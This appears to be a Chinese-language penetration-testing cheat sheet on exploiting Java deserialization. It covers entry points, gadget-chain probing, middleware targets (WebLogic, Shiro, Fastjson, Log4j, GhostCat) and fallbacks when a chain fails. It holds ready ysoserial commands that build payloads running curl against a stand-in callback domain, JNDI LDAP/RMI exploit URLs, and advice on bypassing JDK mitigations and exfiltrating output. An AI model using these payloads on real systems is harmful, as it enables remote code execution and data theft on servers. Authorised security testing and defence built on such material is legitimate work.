# Java 反序列化

## 入口识别

- Cookie：`rememberMe`、`JSESSIONID` 以外的长 base64、`VIEWSTATE`
- Header：`X-…` 自定义头里的 base64
- Body：`application/x-java-serialized-object`、二进制以 `AC ED 00 05` 开头
- 协议端口：T3/IIOP（WebLogic 7001）、RMI 1099、AJP 8009、JMX 1090、Jenkins CLI 50000
- JSON 库：Fastjson `@type`、Jackson 默认类型 `["类", {...}]`

## 探测顺序

1. URLDNS：只触发 DNS，不执行命令，用来确认"这里真的会反序列化"
2. 常见链：CommonsCollections 1–7 → CommonsBeanutils → Spring → Groovy → JDK7u21
3. 无第三方依赖时：JNDI 注入（LDAP/RMI）+ 本地已知类
4. 有版本信息时：直接对已知 CVE 链

```bash
java -jar ysoserial.jar CommonsCollections5 "curl http://OAST_DOMAIN/x" | base64 -w0
java -jar ysoserial.jar URLDNS "http://OAST_DOMAIN/x" | base64 -w0
```

## JNDI

```text
ldap://OAST_DOMAIN:1389/Exploit
rmi://OAST_DOMAIN:1099/Exploit
```

- JDK 8u191+ / 6u211+ / 7u201+ 默认关闭远程 codebase；改走本地类（Tomcat BeanFactory、Groovy 等）
- 高版本可试 `ldap://` 返回序列化对象（`javaSerializedData`），让客户端本地反序列化

## 中间件速查

| 端口 / 特征 | 方向 |
| --- | --- |
| 7001 / 7002 + T3 握手 | WebLogic T3/IIOP |
| 8009 + `AJP13` | GhostCat 文件读取 / 包含 |
| 1099 RMI Registry | `bind` 恶意对象或打客户端 |
| `rememberMe=deleteMe` | Shiro 默认密钥爆破 → 链 |
| `@type` 报错含 fastjson 版本 | 按版本选 payload |
| Log4j 版本 + 用户输入进日志 | `${jndi:ldap://…}` |

## 判定

- URLDNS 回连 = 反序列化点确认
- 命令执行：OAST 收到 HTTP/DNS，或延时盲判稳定
- 只回连不代表 RCE：DNS 可能来自 URLDNS 本身
- 失败链记录依赖名与版本，下一步换链

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 类过滤 / 黑名单 | 换链（不同入口类）、JNDI 本地类 |
| 无第三方依赖 | 找 JDK 自带链或处理协议层 |
| 反序列化前有签名 | 找密钥泄漏、或改走别的入口 |
| 只读不回显 | 外带 + 写文件到可访问目录 |
